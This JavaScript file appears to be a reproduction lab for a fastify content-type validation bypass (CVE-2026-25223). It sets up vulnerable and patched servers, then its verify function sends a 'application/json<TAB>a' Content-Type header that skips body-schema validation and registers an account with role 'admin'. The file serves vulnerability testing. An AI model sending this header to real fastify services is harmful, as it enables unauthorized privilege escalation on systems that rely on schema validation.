// Reference lab on the REAL package: fastify with a per-content-type body schema
// (schema.body.content['application/json']) on POST /api/signup that only allows role "user".
// Vulnerable: fastify 5.7.1. "Content-Type: application/json<TAB>a" is still parsed as JSON, but the
// validator looks up the schema under a different media type, finds none, and skips validation, so
// role "admin" is accepted (GHSA-jx2c-rxcm-jvmq, CVE-2026-25223). Patched: fastify 5.7.2, which
// answers 415 for that header.
// Note from building this lab: the later leading-space variant (" application/json",
// CVE-2026-33806, fastify 5.3.2 to 5.8.4) did NOT reproduce over plain HTTP/1.1 on Node, whose
// parser strips the leading space before fastify sees the header; it is not asserted here.
import { createRequire } from 'node:module';
import { client } from './_kit.mjs';

export const meta = { playbook: 'content-type-schema-bypass' };
const require = createRequire(import.meta.url);

export async function start({ patched }) {
  const Fastify = require(patched ? 'fastify-5.7.2' : 'fastify-5.7.1');
  const app = Fastify();
  const accounts = [];
  app.get('/api', async () => ({ routes: ['POST /api/signup  {email, role?}  (role must be "user")', 'GET /api/accounts'] }));
  app.get('/api/accounts', async () => accounts);
  app.post(
    '/api/signup',
    {
      schema: {
        body: {
          content: {
            'application/json': {
              schema: {
                type: 'object',
                required: ['email'],
                additionalProperties: false,
                properties: { email: { type: 'string' }, role: { type: 'string', enum: ['user'] } },
              },
            },
          },
        },
      },
    },
    async (req) => {
      const account = { email: req.body.email, role: req.body.role ?? 'user' };
      accounts.push(account);
      return { created: account };
    },
  );
  await app.listen({ port: 0, host: '127.0.0.1' });
  return { url: `http://127.0.0.1:${app.server.address().port}`, close: () => app.close() };
}

export async function verify(base) {
  const http = client(base);
  await http('GET', '/api');
  const asJson = (ct) => ({ headers: { 'content-type': ct } });
  const ok = await http('POST', '/api/signup', { body: { email: 'casey@ridge.example' }, ...asJson('application/json') });
  const refused = await http('POST', '/api/signup', { body: { email: 'eve@ridge.example', role: 'admin' }, ...asJson('application/json') });
  const hit = await http('POST', '/api/signup', { body: { email: 'eve@ridge.example', role: 'admin' }, ...asJson('application/json\ta') });
  return {
    control: ok.status === 200 && ok.json?.created?.role === 'user' && refused.status === 400 && refused.json?.code === 'FST_ERR_VALIDATION',
    controlEvidence: `plain signup ${ok.status} (role ${ok.json?.created?.role}), role "admin" with application/json → ${refused.status} ${refused.json?.code}`,
    ok: hit.status === 200 && hit.json?.created?.role === 'admin',
    evidence: `role "admin" with "application/json\\ta" → ${hit.status}${hit.json?.created ? ` (created with role ${hit.json.created.role})` : ` ${hit.json?.code ?? ''}`}`,
    steps: ['find-content-schema', 'baseline-control', 'content-type-variants', 'verify'],
  };
}
